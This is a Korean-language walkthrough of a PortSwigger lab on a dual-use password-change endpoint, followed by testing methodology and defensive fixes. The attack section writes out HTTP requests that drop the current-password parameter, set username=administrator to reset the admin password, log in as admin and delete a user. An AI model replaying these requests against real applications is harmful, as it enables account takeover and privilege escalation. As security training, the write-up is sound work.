# Lab: Weak isolation on dual-use endpoint

## 개요

- **난이도**: Practitioner
- **주제**: Business Logic — 이중 용도 엔드포인트 / 파라미터 누락 우회 / 수평·수직 권한 상승
- **링크**: https://portswigger.net/web-security/logic-flaws/examples/lab-logic-flaws-weak-isolation-on-dual-use-endpoint

## 목표

계정 관리 기능의 로직 결함을 이용해 **administrator 계정의 비밀번호를 변경**하고,
관리자 패널에서 `carlos` 를 삭제한다.

- 계정: `wiener:peter`
- 목표: administrator 로그인 → `/admin` → `carlos` 삭제

## 배경 개념 — 이중 용도 엔드포인트(Dual-use Endpoint)

```
[이중 용도 엔드포인트란]
  하나의 엔드포인트가 여러 권한/상황에서 재사용되는 기능.
  예) /my-account/change-password
      - 일반 사용자가 자기 비밀번호를 바꿀 때
      - 관리자/내부 기능이 다른 사용자의 비밀번호를 바꿀 때

[위험한 가정]
  "이 요청은 항상 로그인한 본인이 보낸 것이다."
  "current-password 가 항상 포함되어 있을 것이다."
  "username 은 세션 사용자와 같을 것이다."

  이런 가정을 서버가 검증하지 않으면,
  파라미터를 조작하거나 누락시켜 권한 경계를 넘을 수 있다.
```

```
[이 랩의 핵심]
  비밀번호 변경 요청에서 current-password 를 "삭제"하면
  현재 비밀번호 검증이 생략된다.
  또한 변경 대상 사용자가 요청의 username 파라미터로 결정된다.
  → username=administrator 로 바꿔 관리자 비밀번호를 재설정할 수 있다.
```

## 취약 지점

```
[근본 원인]
  1) 비밀번호 변경 대상이 세션이 아니라 요청의 username 파라미터로 결정된다.
  2) current-password 파라미터가 없으면 검증을 건너뛴다.
     (필수 입력 누락 시 실패가 아니라 "검사 생략"으로 처리)
  3) 일반 사용자와 관리자 기능이 같은 엔드포인트를 공유하지만
     권한 검사가 충분히 분리되어 있지 않다.
  4) 현재 세션 사용자와 요청 username 의 일치 여부를 확인하지 않는다.
```

## 공격 단계

### 1단계 — 정상 비밀번호 변경 요청 관찰

`wiener:peter` 로 로그인한 뒤 **My account** 페이지에서 비밀번호 변경 요청을 확인한다.

```http
POST /my-account/change-password HTTP/1.1
Host: <lab-host>
Content-Type: application/x-www-form-urlencoded

csrf=<token>&username=wiener&current-password=peter&new-password-1=<new>&new-password-2=<new>
```

```
[파라미터 구조]
  username         : 변경 대상 사용자
  current-password : 현재 비밀번호
  new-password-1/2 : 새 비밀번호와 확인
```

### 2단계 — current-password 누락 시 검증 우회 확인

Repeater 등으로 `current-password` 파라미터를 **완전히 제거**하고 전송한다.

```http
POST /my-account/change-password HTTP/1.1
Host: <lab-host>
Content-Type: application/x-www-form-urlencoded

csrf=<token>&username=wiener&new-password-1=<new>&new-password-2=<new>
```

```
[결과]
  "Password changed successfully!"
  → 현재 비밀번호 없이도 변경이 성공한다.
  → 파라미터가 없으면 검증을 생략하는 로직 결함.
```

### 3단계 — username 을 administrator 로 변경

같은 요청에서 `username` 만 `administrator` 로 바꿔 전송한다.

```http
POST /my-account/change-password HTTP/1.1
Host: <lab-host>
Content-Type: application/x-www-form-urlencoded

csrf=<token>&username=administrator&new-password-1=AdminPass123!&new-password-2=AdminPass123!
```

```
[결과]
  "Password changed successfully!"
  → 요청자가 일반 사용자(wiener)임에도
    변경 대상이 administrator 로 바뀌어 관리자 비밀번호가 재설정된다.
```

### 4단계 — administrator 로그인 및 carlos 삭제

로그아웃한 뒤 새 세션에서 administrator 계정으로 로그인한다.

```http
POST /login HTTP/1.1
Host: <lab-host>
Content-Type: application/x-www-form-urlencoded

csrf=<token>&username=administrator&password=AdminPass123!
```

```
[결과]
  302 → /my-account?id=administrator
  → 관리자 권한 획득
```

관리자 패널에서 `carlos` 삭제 링크를 호출한다.

```http
GET /admin/delete?username=carlos HTTP/1.1
Host: <lab-host>
Cookie: session=<administrator-session>
```

```
[정리]
  정상 변경 요청 관찰
    → current-password 제거 → 검증 생략 확인
    → username=administrator 로 변경 → 관리자 비밀번호 재설정
    → administrator 로그인 → /admin 에서 carlos 삭제 → 랩 해결
```

## 이중 용도 엔드포인트 테스트 방법론

```
[1] 기능이 재사용되는 엔드포인트 식별
  - 계정 관리, 권한 변경, 프로필 수정, 초대/회원 관리 등
  - 같은 URL/핸들러가 일반 사용자와 관리자 양쪽에서 쓰이는지 확인.

[2] 대상 식별자 조작
  - username, userId, accountId 등 "누구를 대상으로 하는가" 파라미터를 변조.
  - 세션 사용자와 요청 대상이 일치하는지 서버가 검증하는지 확인.

[3] 필수 파라미터 누락/변형
  - current-password, otp, csrf 등 검증용 파라미터를 제거.
  - 누락 시 "거부"인지 "검사 생략"인지 확인.
  - 빈 값, 배열, 중복 파라미터, 대소문자 변형도 시도.

[4] 권한 경계 확인
  - 일반 사용자 세션으로 관리자 대상 작업이 가능한지.
  - 낮은 권한으로 높은 권한 기능을 호출할 수 있는지.

[5] 상태 변화 검증
  - 비밀번호 변경 후 실제 로그인 가능 여부 확인.
  - 기존 세션 무효화/재인증 여부 확인.
```

## 방어

```
[근본 원칙]
  변경 대상은 요청 파라미터가 아니라 "인증된 세션"에서 결정한다.
  검증 파라미터가 없으면 작업을 거부(fail closed)한다.

[구체적 방어]
  1. 대상 사용자를 세션에서 도출
     - 일반 사용자의 비밀번호 변경은 세션 사용자로 고정.
     - 관리자 기능이 별도로 필요하면 권한 검사를 거친 별도 엔드포인트로 분리.

  2. 필수 검증 파라미터 강제
     - current-password 가 없거나 비어 있으면 즉시 거부.
     - OTP·CSRF 등도 누락 시 실패하도록 구현.
     - "파라미터가 없으면 검사 생략" 같은 조건문을 제거.

  3. 이중 용도 기능 분리
     - 일반 사용자용 / 관리자용 로직을 분리하거나
       명시적인 역할(RBAC) 검사를 공통 미들웨어로 적용.
     - 관리자 작업은 대상 사용자와 무관하게 관리자 권한을 먼저 검증.

  4. 재인증과 세션 관리
     - 민감한 변경 전 비밀번호 재입력 요구.
     - 비밀번호 변경 시 기존 세션 무효화 및 재로그인 유도.
     - 변경 이벤트 로깅/알림.

  5. 테스트
     - 대상 식별자 변조, 검증 파라미터 누락, 낮은 권한으로 관리자 기능 호출 등
       권한 경계 테스트를 자동화.
```

## 핵심 정리

- `/my-account/change-password` 는 일반 사용자와 관리자 기능이 공유되는 **이중 용도 엔드포인트**였다.
- `current-password` 를 제거하면 현재 비밀번호 검증이 **생략**되었고,
  `username` 파라미터로 변경 대상이 결정되어 `username=administrator` 로 관리자 비밀번호를 재설정할 수 있었다.
- 본질은 **대상 사용자를 클라이언트 입력으로 신뢰**하고, **검증 파라미터 누락을 실패로 처리하지 않은 것**이다.
- 방어는 **세션 기반 대상 결정 + 필수 검증 파라미터 강제 + 이중 용도 기능 분리/RBAC**이다.

## 배운 점

- 같은 엔드포인트를 여러 권한 맥락에서 재사용하면 "누가, 누구를 대상으로" 하는지 검증이 쉽게 빠진다.
- 보안 검사는 파라미터가 있을 때만 수행하는 방식이 아니라, **없으면 거부**해야 한다.
- 비밀번호 변경처럼 민감한 기능은 대상 식별자를 요청에서 받지 말고 세션에서 도출해야 한다.
- 파라미터 하나를 지우는 것만으로 권한 상승이 가능하다는 점이 비즈니스 로직 취약점의 전형적인 예다.
